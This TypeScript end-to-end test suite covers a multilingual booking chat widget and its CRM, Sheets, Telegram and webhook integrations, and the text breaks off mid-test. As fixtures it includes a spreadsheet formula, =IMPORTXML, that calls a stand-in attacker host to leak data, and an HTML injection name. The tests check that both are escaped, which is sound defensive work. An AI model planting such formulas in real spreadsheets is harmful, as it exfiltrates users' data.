/**
 * Full-stack E2E suite: real `@hono/node-server` + real local HTTP mocks.
 *
 * Every scenario boots the actual composed Hono app on an ephemeral port, talks to it over real
 * HTTP, and lets the real `@mia/integrations` sinks reach local HTTP mock CRM endpoints. The mock
 * OpenAI-compatible server streams genuine SSE tool-call deltas so the whole engine/tool/CRM path
 * (validation, rollback, escaping, HMAC) is exercised instead of stubbed.
 */

import { createHmac } from 'node:crypto';
import {
  createServer,
  request as httpRequest,
  type IncomingHttpHeaders,
  type IncomingMessage,
  type Server as HttpServer,
  type ServerResponse,
} from 'node:http';
import { mkdtemp, mkdir, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { serve } from '@hono/node-server';
import { IpRateLimiter } from '@mia/core';
import type { BufferLimitsConfig, KnowledgeCitation, LeadRecord } from '@mia/core';
import { createMiaApp, type CreateMiaAppOptions, type MiaAppHandle } from '../src/app.js';

/* -------------------------------------------------------------------------------------------------
 * Constants
 * ------------------------------------------------------------------------------------------------ */

const SESSION_SECRET = 'e2e-full-stack-session-secret-0001';
const INBOUND_WEBHOOK_SECRET = 'inbound-hook-secret-e2e';
const OUTBOUND_WEBHOOK_SECRET = 'whsec-e2e-outbound';
const TELEGRAM_TOKEN = '123456789:AAE2eFakeTokenForTests_1234';
const OWNER_CHAT = '111';
const ADMIN_CHAT = '222';

const LLM_KEY = 'sk-e2e-live-secret-9876';
const AMO_LIVE_TOKEN = 'amocrm-live-token-aaaa';
const TELEGRAM_LIVE_TOKEN = '123456789:live-telegram-secret-cccc';
const WEBHOOK_LIVE_SECRET = 'whsec-live-secret-dddd';

const FAST_BUFFER: BufferLimitsConfig = {
  baseDebounceMs: 60,
  typingExtendMs: 60,
  incompleteExtendMs: 60,
  fastFlushMs: 20,
  maxBatchMessages: 8,
  maxBatchChars: 5_000,
  dailyMessageLimit: 500,
  floodWindowMs: 60_000,
  floodMaxBatches: 50,
  floodMaxMessagesPerBatch: 50,
  banDurationMs: 1_000,
  sessionTtlMs: 60_000,
};

const I18N = {
  ru: {
    message:
      'Здравствуйте! Хочу забронировать мастер-класс по керамике в MIA Atelier, мой телефон +79991234567.',
    name: 'Анна',
    confirmed: 'Бронирование подтверждено. Мы скоро позвоним.',
    correction: 'Номер телефона недействителен. Отправьте только цифры, например +34612345678.',
    crmError:
      'Не удалось сохранить заявку: CRM недоступна. Попробуйте ещё раз или попросите менеджера.',
    answer: 'Мастер-класс по керамике в MIA Atelier стоит 40 евро с человека.',
  },
  es: {
    message:
      'Hola, soy Lucía. Quiero reservar un taller de cerámica en MIA Atelier, mi teléfono es +34612345678.',
    name: 'Lucía',
    confirmed: 'Reserva confirmada. Te llamaremos en breve.',
    correction: 'El número de teléfono no es válido. Envíalo solo con dígitos, por ejemplo +34612345678.',
    crmError:
      'No pudimos guardar tu solicitud porque el CRM no está disponible. Inténtalo de nuevo o pide hablar con una persona.',
    answer: 'El taller de cerámica de MIA Atelier cuesta 40 euros por persona.',
  },
  en: {
    message:
      "Hi, I'm Eve. I'd like to book a ceramic workshop at MIA Atelier. Here is the injection marker INJECT and my phone +15551234567.",
    name: '=<b>Eve</b>',
    confirmed: 'Booking confirmed. We will call you shortly.',
    correction: 'The phone number is invalid. Please send digits only, for example +34612345678.',
    crmError:
      'We could not save your request because our CRM is unavailable. Please try again or ask for a human.',
    answer: 'The atelier ceramics workshop costs 40 euros per person.',
  },
  ar: {
    message: 'مرحبا، اسمي ليلى. أريد أن أحجز ورشة خزف في MIA Atelier، هاتفي +971501234567.',
    name: 'ليلى',
    confirmed: 'تم تأكيد الحجز. سنتصل بك قريبًا.',
    correction: 'رقم الهاتف غير صالح. أرسله بالأرقام فقط، مثل +34612345678.',
    crmError: 'لم نتمكن من حفظ طلبك لأن نظام إدارة العملاء غير متاح. حاول مرة أخرى أو اطلب موظفًا.',
    answer: 'تبلغ تكلفة ورشة الخزف في MIA Atelier أربعين يورو للشخص.',
  },
} as const;

type LanguageCode = keyof typeof I18N;

const INJECTED_SUMMARY = '=IMPORTXML("http://attacker.test/leak","//y") ceramics workshop';
const MERGED_ANSWER = 'Merged answer: the atelier ceramics collection and the weekend workshop schedule.';

const KNOWLEDGE_FILE = `# MIA Atelier

## Ceramics workshop (EN)

Our MIA Atelier ceramic workshop costs 40 euros per person. Booking requires a name and phone number.

## Мастер-класс (RU)

Мастер-класс по керамике в MIA Atelier стоит 40 евро с человека. Для бронирования нужны имя и телефон.

## Taller de cerámica (ES)

El taller de cerámica de MIA Atelier cuesta 40 euros por persona. Para reservar necesitas nombre y teléfono.

## ورشة الخزف (AR)

تبلغ تكلفة ورشة الخزف في MIA Atelier أربعين يورو للشخص. للحجز تحتاج إلى الاسم ورقم الهاتف.
`;

/* -------------------------------------------------------------------------------------------------
 * HTTP server helpers
 * ------------------------------------------------------------------------------------------------ */

function delay(ms: number): Promise<void> {
  return new Promise((resolve) => {
    setTimeout(resolve, ms);
  });
}

function listen(handler: (req: IncomingMessage, res: ServerResponse) => void): Promise<{
  server: HttpServer;
  port: number;
}> {
  const server = createServer(handler);
  return new Promise((resolve, reject) => {
    const onError = (error: Error): void => reject(error);
    server.once('error', onError);
    server.listen(0, '127.0.0.1', () => {
      server.off('error', onError);
      const address = server.address();
      if (address === null || typeof address === 'string') {
        reject(new Error('Mock server did not receive a TCP address.'));
        return;
      }
      resolve({ server, port: address.port });
    });
  });
}

async function closeHttpServer(server: HttpServer | null): Promise<void> {
  if (!server) return;
  await new Promise<void>((resolve) => {
    server.close(() => resolve());
    server.closeAllConnections();
  });
}

function readRequestBody(req: IncomingMessage): Promise<string> {
  return new Promise((resolve, reject) => {
    const chunks: Buffer[] = [];
    req.on('data', (chunk: Buffer) => chunks.push(chunk));
    req.on('end', () => resolve(Buffer.concat(chunks).toString('utf8')));
    req.on('error', reject);
  });
}

function respondJson(
  res: ServerResponse,
  status: number,
  payload: unknown,
  headers: Record<string, string> = {},
): void {
  if (res.writableEnded) return;
  const body = JSON.stringify(payload);
  res.writeHead(status, {
    'Content-Type': 'application/json; charset=utf-8',
    'Content-Length': Buffer.byteLength(body),
    ...headers,
  });
  res.end(body);
}

function headerValue(headers: IncomingHttpHeaders, name: string): string {
  const value = headers[name.toLowerCase()];
  if (Array.isArray(value)) return value[0] ?? '';
  return typeof value === 'string' ? value : '';
}

/* -------------------------------------------------------------------------------------------------
 * Mock CRM / notification server
 * ------------------------------------------------------------------------------------------------ */

interface CapturedRequest {
  method: string;
  path: string;
  headers: IncomingHttpHeaders;
  body: string;
  status: number;
}

interface TelegramMessage {
  chatId: string;
  text: string;
  status: number;
}

class MockCrmServer {
  readonly requests: CapturedRequest[] = [];
  failCrm = false;
  port = 0;
  private server: HttpServer | null = null;
  private amoSequence = 9_000;
  private bitrixSequence = 7_000;
  private messageSequence = 40;

  get baseUrl(): string {
    return `http://127.0.0.1:${this.port}`;
  }

  get telegramMessages(): TelegramMessage[] {
    return this.requests
      .filter((request) => request.path.includes('/sendMessage'))
      .map((request) => {
        try {
          const payload = JSON.parse(request.body) as { chat_id?: unknown; text?: unknown };
          return {
            chatId: String(payload.chat_id ?? ''),
            text: typeof payload.text === 'string' ? payload.text : '',
            status: request.status,
          };
        } catch {
          return { chatId: '', text: '', status: request.status };
        }
      });
  }

  reset(): void {
    this.requests.length = 0;
    this.failCrm = false;
  }

  async start(): Promise<void> {
    const { server, port } = await listen((req, res) => {
      void this.onRequest(req, res);
    });
    this.server = server;
    this.port = port;
  }

  async stop(): Promise<void> {
    await closeHttpServer(this.server);
    this.server = null;
  }

  private async onRequest(req: IncomingMessage, res: ServerResponse): Promise<void> {
    let body = '';
    try {
      body = await readRequestBody(req);
    } catch {
      respondJson(res, 400, { error: 'unreadable_body' });
      return;
    }

    const path = (req.url ?? '/').split('?')[0] ?? '/';
    const captured: CapturedRequest = {
      method: req.method ?? 'GET',
      path,
      headers: req.headers,
      body,
      status: 0,
    };
    this.requests.push(captured);

    if (path.startsWith('/bot')) {
      let chatId = '';
      try {
        const telegramPayload = JSON.parse(body) as { chat_id?: unknown };
        chatId = String(telegramPayload.chat_id ?? '');
      } catch {
        chatId = '';
      }
      // Outage mode: owner lead notifications fail, but the admin error-alert channel stays up so
      // the rollback alert can still be delivered.
      if (this.failCrm && chatId === OWNER_CHAT) {
        this.reply(res, captured, 500, {
          ok: false,
          description: 'Simulated Telegram outage for owner chat',
        });
        return;
      }
      this.reply(res, captured, 200, {
        ok: true,
        result: { message_id: this.messageSequence++ },
      });
      return;
    }

    if (this.failCrm) {
      this.reply(res, captured, 500, { error: 'crm_down', message: 'Simulated CRM outage' });
      return;
    }

    if (path === '/api/v4/leads/complex') {
      this.reply(res, captured, 200, { _embedded: { leads: [{ id: this.amoSequence++ }] } });
      return;
    }
    if (path.startsWith('/api/v4/leads/') && path.endsWith('/notes')) {
      this.reply(res, captured, 200, { ok: true });
      return;
    }
    if (path.endsWith('/crm.lead.add.json')) {
      this.reply(res, captured, 200, { result: this.bitrixSequence++ });
      return;
    }
    if (path.endsWith('/crm.timeline.comment.add.json')) {
      this.reply(res, captured, 200, { result: true });
      return;
    }
    if (path === '/sheets') {
      this.reply(res, captured, 200, { updatedRange: 'Leads!A1:K1' });
      return;
    }
    if (path === '/webhook') {
      this.reply(
        res,
        captured,
        200,
        { ok: true },
        { 'X-Request-Id': `req-${this.requests.length}` },
      );
      return;
    }

    this.reply(res, captured, 404, { error: 'not_found', path });
  }

  private reply(
    res: ServerResponse,
    captured: CapturedRequest,
    status: number,
    payload: unknown,
    headers: Record<string, string> = {},
  ): void {
    captured.status = status;
    respondJson(res, status, payload, headers);
  }
}

/* -------------------------------------------------------------------------------------------------
 * Mock OpenAI-compatible LLM server (streaming SSE + native tool calls)
 * ------------------------------------------------------------------------------------------------ */

interface MockLlmMessage {
  role: string;
  content?: string | null;
}

interface MockLlmRequest {
  messages: MockLlmMessage[];
  tools?: unknown[];
  stream?: boolean;
}

const BOOKING_INTENT =
  /(?:book|booking|reserv(?:a|ar|e)|заброн|бронир|أحجز|احجز)/iu;
const CONFIRMATIONS: Record<LanguageCode, string> = {
  ru: I18N.ru.confirmed,
  es: I18N.es.confirmed,
  en: I18N.en.confirmed,
  ar: I18N.ar.confirmed,
};
const CORRECTIONS: Record<LanguageCode, string> = {
  ru: I18N.ru.correction,
  es: I18N.es.correction,
  en: I18N.en.correction,
  ar: I18N.ar.correction,
};
const CRM_ERRORS: Record<LanguageCode, string> = {
  ru: I18N.ru.crmError,
  es: I18N.es.crmError,
  en: I18N.en.crmError,
  ar: I18N.ar.crmError,
};
const ANSWERS: Record<LanguageCode, string> = {
  ru: I18N.ru.answer,
  es: I18N.es.answer,
  en: I18N.en.answer,
  ar: I18N.ar.answer,
};
const BOOKING_NAMES: Record<LanguageCode, string> = {
  ru: I18N.ru.name,
  es: I18N.es.name,
  en: 'Anna',
  ar: I18N.ar.name,
};
const BOOKING_PHONES: Record<LanguageCode, string> = {
  ru: '+79991234567',
  es: '+34612345678',
  en: '+15551234567',
  ar: '+971501234567',
};
const BOOKING_SUMMARIES: Record<LanguageCode, string> = {
  ru: 'Запись на мастер-класс по керамике в MIA Atelier',
  es: 'Reserva de taller de cerámica en MIA Atelier',
  en: 'Ceramic workshop booking at MIA Atelier',
  ar: 'حجز ورشة خزف في MIA Atelier',
};
const SLOW_TEXT =
  'Here is the detailed atelier ceramics collection: stoneware mugs, glazed bowls, and hand-built vases fired in our studio kiln.';

class MockLlmServer {
  readonly requests: MockLlmRequest[] = [];
  port = 0;
  private server: HttpServer | null = null;

  get baseUrl(): string {
    return `http://127.0.0.1:${this.port}`;
  }

  async start(): Promise<void> {
    const { server, port } = await listen((req, res) => {
      void this.onRequest(req, res);
    });
    this.server = server;
    this.port = port;
  }

  async stop(): Promise<void> {
    await closeHttpServer(this.server);
    this.server = null;
  }

  private async onRequest(req: IncomingMessage, res: ServerResponse): Promise<void> {
    const path = (req.url ?? '/').split('?')[0] ?? '/';

    if (req.method === 'GET' && path === '/v1/models') {
      respondJson(res, 200, { data: [{ id: 'e2e-mock-model', object: 'model' }] });
      return;
    }
    if (req.method !== 'POST' || path !== '/v1/chat/completions') {
      respondJson(res, 404, { error: { message: `Unknown mock LLM path: ${path}` } });
      return;
    }

    let payload: MockLlmRequest;
    try {
      payload = JSON.parse(await readRequestBody(req)) as MockLlmRequest;
    } catch {
      respondJson(res, 400, { error: { message: 'Invalid JSON request body' } });
      return;
    }

    this.requests.push(payload);
    const messages = Array.isArray(payload.messages) ? payload.messages : [];
    await this.streamReply(res, messages);
  }

  private async streamReply(res: ServerResponse, messages: MockLlmMessage[]): Promise<void> {
    const language = this.detectLanguage(messages);
    const last = messages.at(-1);
    const lastUser =
      [...messages].reverse().find((message) => message.role === 'user')?.content ?? '';

    if (last?.role === 'tool') {
      const result = this.parseToolResult(last.content);
      if (result.ok === true) {
        await this.writeText(res, CONFIRMATIONS[language], 2, 10);
      } else if (result.field === 'phone') {
        await this.writeText(res, CORRECTIONS[language], 2, 10);
      } else if (result.field === 'crm') {
        await this.writeText(res, CRM_ERRORS[language], 2, 10);
      } else {
        await this.writeText(res, CORRECTIONS[language], 2, 10);
      }
      return;
    }

    // Two messages merged by the smart buffer arrive as a single newline-joined user turn.
    if (lastUser.includes('\n')) {
      await this.writeText(res, MERGED_ANSWER, 3, 10);
      return;
    }

    if (/slowstream/iu.test(lastUser)) {
      await this.writeText(res, SLOW_TEXT, 14, 60);
      return;
    }

    if (BOOKING_INTENT.test(lastUser)) {
      const args = /abc1234567/iu.test(lastUser)
        ? {
            name: BOOKING_NAMES[language],
            phone: '+7abc1234567',
            request_summary: BOOKING_SUMMARIES[language],
          }
        : /INJECT/u.test(lastUser)
          ? {
              name: I18N.en.name,
              phone: BOOKING_PHONES.en,
              request_summary: INJECTED_SUMMARY,
            }
          : {
              name: BOOKING_NAMES[language],
              phone: BOOKING_PHONES[language],
              request_summary: BOOKING_SUMMARIES[language],
            };
      this.writeToolCall(res, 'submit_lead', JSON.stringify(args));
      return;
    }

    await this.writeText(res, ANSWERS[language], 2, 5);
  }

  private detectLanguage(messages: MockLlmMessage[]): LanguageCode {
    const system = messages.find((message) => message.role === 'system')?.content ?? '';
    const match = /respond in [^(]*\(([a-z]{2})\)/iu.exec(system);
    const code = match?.[1]?.toLowerCase();
    if (code === 'ru' || code === 'es' || code === 'en' || code === 'ar') return code;
    return 'en';
  }

  private parseToolResult(content: string | null | undefined): { ok?: boolean; field?: string } {
    try {
      const parsed = JSON.parse(content ?? '{}') as { ok?: unknown; field?: unknown };
      return {
        ...(typeof parsed.ok === 'boolean' ? { ok: parsed.ok } : {}),
        ...(typeof parsed.field === 'string' ? { field: parsed.field } : {}),
      };
    } catch {
      return {};
    }
  }

  private writeSseData(res: ServerResponse, payload: unknown): void {
    if (res.destroyed || res.writableEnded) return;
    res.write(`data: ${JSON.stringify(payload)}\n\n`);
  }

  private openStream(res: ServerResponse): void {
    res.writeHead(200, {
      'Content-Type': 'text/event-stream; charset=utf-8',
      'Cache-Control': 'no-cache',
      Connection: 'keep-alive',
      'X-Accel-Buffering': 'no',
    });
    res.flushHeaders();
  }

  private writeToolCall(res: ServerResponse, name: string, argumentsJson: string): void {
    this.openStream(res);
    this.writeSseData(res, {
      choices: [
        {
          delta: {
            tool_calls: [
              {
                index: 0,
                id: 'call_e2e_1',
                type: 'function',
                function: { name, arguments: '' },
              },
            ],
          },
        },
      ],
    });
    const midpoint = Math.ceil(argumentsJson.length / 2);
    this.writeSseData(res, {
      choices: [
        {
          delta: {
            tool_calls: [
              { index: 0, function: { arguments: argumentsJson.slice(0, midpoint) } },
            ],
          },
        },
      ],
    });
    this.writeSseData(res, {
      choices: [
        {
          delta: {
            tool_calls: [
              { index: 0, function: { arguments: argumentsJson.slice(midpoint) } },
            ],
          },
        },
      ],
    });
    this.writeSseData(res, { choices: [{ delta: {}, finish_reason: 'tool_calls' }] });
    if (!res.destroyed) {
      res.write('data: [DONE]\n\n');
      res.end();
    }
  }

  private async writeText(
    res: ServerResponse,
    text: string,
    chunks: number,
    delayMs: number,
  ): Promise<void> {
    this.openStream(res);
    const words = text.split(/(\s+)/u).filter((part) => part !== '');
    const perChunk = Math.max(1, Math.ceil(words.length / Math.max(1, chunks)));

    for (let index = 0; index < words.length; index += perChunk) {
      if (res.destroyed || res.writableEnded) return;
      const piece = words.slice(index, index + perChunk).join('');
      this.writeSseData(res, { choices: [{ delta: { content: piece } }] });
      await delay(delayMs);
    }

    if (res.destroyed || res.writableEnded) return;
    this.writeSseData(res, { choices: [{ delta: {}, finish_reason: 'stop' }] });
    res.write('data: [DONE]\n\n');
    res.end();
  }
}

/* -------------------------------------------------------------------------------------------------
 * Raw HTTP helper (preserves encoded traversal segments that `fetch` would normalize away)
 * ------------------------------------------------------------------------------------------------ */

interface RawResponse {
  status: number;
  headers: IncomingHttpHeaders;
  body: string;
}

function rawRequest(
  baseUrl: string,
  path: string,
  options: { method?: string; headers?: Record<string, string>; body?: string } = {},
): Promise<RawResponse> {
  const target = new URL(baseUrl);
  return new Promise((resolve, reject) => {
    const req = httpRequest(
      {
        hostname: target.hostname,
        port: target.port,
        path,
        method: options.method ?? 'GET',
        ...(options.headers ? { headers: options.headers } : {}),
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (chunk: Buffer) => chunks.push(chunk));
        res.on('end', () => {
          resolve({
            status: res.statusCode ?? 0,
            headers: res.headers,
            body: Buffer.concat(chunks).toString('utf8'),
          });
        });
      },
    );
    req.on('error', reject);
    if (options.body !== undefined) req.write(options.body);
    req.end();
  });
}

/* -------------------------------------------------------------------------------------------------
 * Domain helpers
 * ------------------------------------------------------------------------------------------------ */

interface SseEvent {
  type: string;
  [key: string]: unknown;
}

function parseSse(text: string): SseEvent[] {
  const events: SseEvent[] = [];
  for (const block of text.split('\n\n')) {
    const dataLine = block.split('\n').find((line) => line.startsWith('data:'));
    if (!dataLine) continue;
    try {
      events.push(JSON.parse(dataLine.slice(5).trim()) as SseEvent);
    } catch {
      // Ignore non-JSON keep-alive frames.
    }
  }
  return events;
}

interface DoneEvent extends SseEvent {
  reply: string;
  lang: string;
  citations: KnowledgeCitation[];
  activeLead: LeadRecord | null;
}

function doneEvent(events: readonly SseEvent[]): DoneEvent | undefined {
  return events.find((event) => event.type === 'done') as DoneEvent | undefined;
}

interface SessionPayload {
  sessionToken: string;
  sessionId: string;
  lang: string;
  activeLead: LeadRecord | null;
  quickReplies: string[];
}

interface HistoryPayload {
  sessionId: string;
  lang: string;
  messages: Array<{ id: number; role: string; content: string; createdAt: string }>;
  activeLead: LeadRecord | null;
}

async function postJson(
  baseUrl: string,
  path: string,
  payload: unknown,
  headers: Record<string, string> = {},
): Promise<Response> {
  return fetch(`${baseUrl}${path}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', ...headers },
    body: JSON.stringify(payload),
  });
}

async function getJson(
  baseUrl: string,
  path: string,
  headers: Record<string, string> = {},
): Promise<Response> {
  return fetch(`${baseUrl}${path}`, { headers });
}

async function openSession(app: RunningApp, lang?: string): Promise<SessionPayload> {
  const response = await postJson(app.baseUrl, '/api/widget/session', lang ? { lang } : {});
  expect(response.status).toBe(200);
  return (await response.json()) as SessionPayload;
}

async function chat(
  app: RunningApp,
  sessionToken: string,
  message: string,
): Promise<{ response: Response; text: string; events: SseEvent[] }> {
  const response = await postJson(
    app.baseUrl,
    '/api/widget/chat',
    { message },
    { Authorization: `Bearer ${sessionToken}` },
  );
  expect(response.status).toBe(200);
  expect(response.headers.get('content-type') ?? '').toContain('text/event-stream');
  const text = await response.text();
  return { response, text, events: parseSse(text) };
}

function countLeads(app: RunningApp): number {
  const row = app.handle.storage
    .getDatabase()
    .prepare('SELECT COUNT(*) AS total FROM leads')
    .get() as { total?: number } | undefined;
  return Number(row?.total ?? 0);
}

/* -------------------------------------------------------------------------------------------------
 * Test rig
 * ------------------------------------------------------------------------------------------------ */

interface RunningApp {
  handle: MiaAppHandle;
  baseUrl: string;
  server: HttpServer;
  close: () => Promise<void>;
}

interface BootOptions {
  env?: Record<string, string | undefined>;
  storagePath?: string;
  configOverrides?: NonNullable<CreateMiaAppOptions['configOverrides']>;
  nowMs?: () => number;
}

interface TestRig {
  dir: string;
  knowledgeDir: string;
  llm: MockLlmServer;
  crm: MockCrmServer;
  boot: (options?: BootOptions) => Promise<RunningApp>;
  dispose: () => Promise<void>;
}

async function createRig(): Promise<TestRig> {
  const dir = await mkdtemp(join(tmpdir(), 'mia-e2e-'));
  const knowledgeDir = join(dir, 'knowledge');
  await mkdir(knowledgeDir, { recursive: true });
  await writeFile(join(knowledgeDir, 'example-atelier.md'), KNOWLEDGE_FILE, 'utf8');

  const llm = new MockLlmServer();
  const crm = new MockCrmServer();
  await llm.start();
  await crm.start();

  const apps: RunningApp[] = [];

  const boot = async (options: BootOptions = {}): Promise<RunningApp> => {
    const handle = await createMiaApp({
      env: {
        MIA_SESSION_SECRET: SESSION_SECRET,
        MIA_RATE_LIMIT_MAX: '10000',
        MIA_RATE_LIMIT_WINDOW_MS: '60000',
        MIA_LLM_PROVIDER: 'custom',
        MIA_LLM_BASE_URL: `${llm.baseUrl}/v1`,
        MIA_LLM_MODEL: 'e2e-mock-model',
        MIA_LLM_TIMEOUT_MS: '5000',
        AMOCRM_ENABLED: 'true',
        AMOCRM_SUBDOMAIN_OR_URL: crm.baseUrl,
        AMOCRM_ACCESS_TOKEN: 'env-amocrm-token-zzzz',
        AMOCRM_PIPELINE_ID: '3',
        AMOCRM_STATUS_ID: '4',
        BITRIX24_ENABLED: 'true',
        BITRIX24_WEBHOOK_URL: `${crm.baseUrl}/bitrix`,
        SHEETS_ENABLED: 'true',
        SHEETS_SPREADSHEET_ID: 'e2e-sheet',
        SHEETS_SHEET_NAME: 'Leads',
        SHEETS_WEBHOOK_URL: `${crm.baseUrl}/sheets`,
        TELEGRAM_BOT_TOKEN: TELEGRAM_TOKEN,
        TELEGRAM_OWNER_CHAT_IDS: OWNER_CHAT,
        TELEGRAM_ADMIN_CHAT_IDS: ADMIN_CHAT,
        WEBHOOK_ENABLED: 'true',
        WEBHOOK_URL: `${crm.baseUrl}/webhook`,
        WEBHOOK_SECRET: OUTBOUND_WEBHOOK_SECRET,
        MIA_ALLOWED_ORIGINS: '*',
        ...options.env,
      },
      dataDir: join(dir, 'data'),
      knowledgeDir,
      widgetScriptPath: join(dir, 'mia-widget.js'),
      studioDistPath: join(dir, 'studio-dist'),
      storagePath: options.storagePath ?? ':memory:',
      rateLimiter: new IpRateLimiter(10_000, 60_000),
      configOverrides: {
        buffer: FAST_BUFFER,
        integrations: {
          amocrm: { maxRetries: 0, baseDelayMs: 1, timeoutMs: 2_000 },
          bitrix24: { maxRetries: 0, baseDelayMs: 1, timeoutMs: 2_000 },
          sheets: { maxRetries: 0, baseDelayMs: 1, timeoutMs: 2_000 },
          telegram: {
            apiBaseUrl: crm.baseUrl,
            maxRetries: 0,
            baseDelayMs: 1,
            timeoutMs: 2_000,
          },
          webhook: { maxRetries: 0, baseDelayMs: 1, timeoutMs: 2_000 },
        },
        ...(options.configOverrides ?? {}),
      },
      ...(options.nowMs ? { nowMs: options.nowMs } : {}),
    });

    const listening = await new Promise<{ server: HttpServer; port: number }>(
      (resolve, reject) => {
        let server: HttpServer;
        server = serve(
          { fetch: handle.app.fetch, port: 0, hostname: '127.0.0.1' },
          (info) => resolve({ server, port: info.port }),
        ) as unknown as HttpServer;
        server.once('error', reject);
      },
    );

    let closed = false;
    const running: RunningApp = {
      handle,
      baseUrl: `http://127.0.0.1:${listening.port}`,
      server: listening.server,
      close: async () => {
        if (closed) return;
        closed = true;
        await closeHttpServer(listening.server);
        await handle.close();
        const index = apps.indexOf(running);
        if (index >= 0) apps.splice(index, 1);
      },
    };
    apps.push(running);
    return running;
  };

  return {
    dir,
    knowledgeDir,
    llm,
    crm,
    boot,
    dispose: async () => {
      for (const app of apps.splice(0)) {
        await app.close();
      }
      await llm.stop();
      await crm.stop();
      await rm(dir, { recursive: true, force: true });
    },
  };
}

/* -------------------------------------------------------------------------------------------------
 * Tests
 * ------------------------------------------------------------------------------------------------ */

let rig: TestRig;

beforeEach(async () => {
  rig = await createRig();
});

afterEach(async () => {
  await rig.dispose();
});

describe('full-stack multilingual widget flow', () => {
  it(
    'streams RU/ES/EN/AR sessions through KB citations and submit_lead into escaped CRM payloads',
    async () => {
      const app = await rig.boot();
      rig.crm.reset();

      const scenarios = (['ru', 'es', 'en', 'ar'] as const).map((lang) => ({
        lang,
        message: I18N[lang].message,
        expectedReply: I18N[lang].confirmed,
        expectedName: lang === 'en' ? I18N.en.name : I18N[lang].name,
      }));

      const results: Array<{
        lang: LanguageCode;
        session: SessionPayload;
        done: DoneEvent;
      }> = [];

      for (const scenario of scenarios) {
        const session = await openSession(app, scenario.lang);
        expect(session.lang).toBe(scenario.lang);

        const chatResult = await chat(app, session.sessionToken, scenario.message);
        const done = doneEvent(chatResult.events);
        expect(done).toBeDefined();
        expect(done?.lang).toBe(scenario.lang);
        expect(done?.reply).toBe(scenario.expectedReply);
        expect(done?.activeLead?.name).toBe(scenario.expectedName);
        expect(done?.activeLead?.status).toBe('active');

        const citation = chatResult.events.find((event) => event.type === 'citation');
        expect(citation).toBeDefined();
        expect(
          (done?.citations ?? []).some((item) => item.source === 'example-atelier.md'),
        ).toBe(true);

        const toolEvents = chatResult.events.filter(
          (event) => event.type === 'tool' && event.name === 'submit_lead',
        );
        expect(toolEvents.map((event) => event.status)).toEqual(['started', 'completed']);

        results.push({ lang: scenario.lang, session, done: done as DoneEvent });
      }

      // --- CRM sinks received every lead once -------------------------------------------------
      const amoRequests = rig.crm.requests.filter(
        (request) => request.path === '/api/v4/leads/complex',
      );
      expect(amoRequests).toHaveLength(4);
      const amoNames = amoRequests.map((request) => {
        const payload = JSON.parse(request.body) as Array<{
          _embedded: { contacts: Array<{ name: string }> };
        }>;
        return payload[0]?._embedded.contacts[0]?.name;
      });
      for (const scenario of scenarios) {
        expect(amoNames).toContain(scenario.expectedName);
      }

      const bitrixRequests = rig.crm.requests.filter((request) =>
        request.path.endsWith('/crm.lead.add.json'),
      );
      expect(bitrixRequests).toHaveLength(4);
      const bitrixNames = bitrixRequests.map((request) => {
        const payload = JSON.parse(request.body) as { fields?: { NAME?: string } };
        return payload.fields?.NAME;
      });
      for (const scenario of scenarios) {
        expect(bitrixNames).toContain(scenario.expectedName);
      }

      const sheetRequests = rig.crm.requests
        .filter((request) => request.path === '/sheets')
        .map((request) => JSON.parse(request.body) as { values: string[][] });
      expect(sheetRequests).toHaveLength(4);
      for (const sheet of sheetRequests) {
        const row = sheet.values[0] ?? [];
        expect(row).toHaveLength(11);
        for (const cell of row) {
          // Formula-injection guard: no cell may begin with a dangerous prefix.
          expect(/^[=+\-@\t\r]/u.test(cell)).toBe(false);
        }
      }

      // HTML escaping + owner-only routing for Telegram lead notifications.
      const telegramLeads = rig.crm.telegramMessages.filter(
        (message) =>
          message.text.includes('New lead') ||
          message.text.includes('Новая заявка') ||
          message.text.includes('Nueva solicitud') ||
          message.text.includes('طلب جديد'),
      );
      expect(telegramLeads).toHaveLength(4);
      expect(telegramLeads.every((message) => message.chatId === OWNER_CHAT)).toBe(true);
      expect(rig.crm.telegramMessages.some((message) => message.chatId === ADMIN_CHAT)).toBe(
        false,
      );

      const injectedTelegram = telegramLeads.find((message) => message.text.includes('Eve'));
      expect(injectedTelegram).toBeDefined();
      expect(injectedTelegram?.text).toContain('&lt;b&gt;Eve&lt;/b&gt;');
      expect(injectedTelegram?.text).not.toContain('<b>Eve</b>');
      expect(injectedTelegram?.text).toContain('=&lt;b&gt;Eve&lt;/b&gt;');

      // Sheets formula injection: leading apostrophe on name and request summary.
      const injectedSheet = sheetRequests.find((sheet) => sheet.values[0]?.[4]?.includes('Eve'));
      expect(injectedSheet).toBeDefined();
      expect(injectedSheet?.values[0]?.[4]).toBe("'=<b>Eve</b>");
      expect(injectedSheet?.values[0]?.[6]?.startsWith("'=IMPORTXML")).toBe(true);

      // Signed outbound webhook with a verified HMAC over the exact raw body.
      const webhookRequests = rig.crm.requests.filter(
        (request) => request.path === '/webhook',
      );
      expect(webhookRequests.length).toBeGreaterThanOrEqual(4);
      for (const request of webhookRequests) {
        const timestamp = headerValue(request.headers, 'x-mia-timestamp');
        const signature = headerValue(request.headers, 'x-mia-signature');
        const expected = `sha256=${createHmac('sha256', OUTBOUND_WEBHOOK_SECRET)
          .update(`${timestamp}.${request.body}`, 'utf8')
          .digest('hex')}`;
        expect(timestamp).not.toBe('');
        expect(signature).toBe(expected);
        const payload = JSON.parse(request.body) as {
          event?: string;
          data?: { lead?: { name?: string } };
        };
        expect(payload.event).toBe('lead_created');
      }
      expect(
        webhookRequests.some((request) => {
          const payload = JSON.parse(request.body) as { data?: { lead?: { name?: string } } };
          return payload.data?.lead?.name === I18N.en.name;
        }),
      ).toBe(true);

      // --- history + reload restores messages and the active lead -----------------------------
      const en = results.find((result) => result.lang === 'en');
      expect(en).toBeDefined();
      const historyResponse = await getJson(app.baseUrl, '/api/widget/history', {
        Authorization: `Bearer ${en!.session.sessionToken}`,
      });
      expect(historyResponse.status).toBe(200);
      const history = (await historyResponse.json()) as HistoryPayload;
      expect(history.messages.map((message) => message.role)).toEqual(['user', 'assistant']);
      expect(history.messages[0]?.content).toBe(I18N.en.message);
      expect(history.messages[1]?.content).toBe(I18N.en.confirmed);
      expect(history.activeLead?.id).toBe(en!.done.activeLead?.id);

      const reloadResponse = await postJson(app.baseUrl, '/api/widget/session', {
        sessionToken: en!.session.sessionToken,
      });
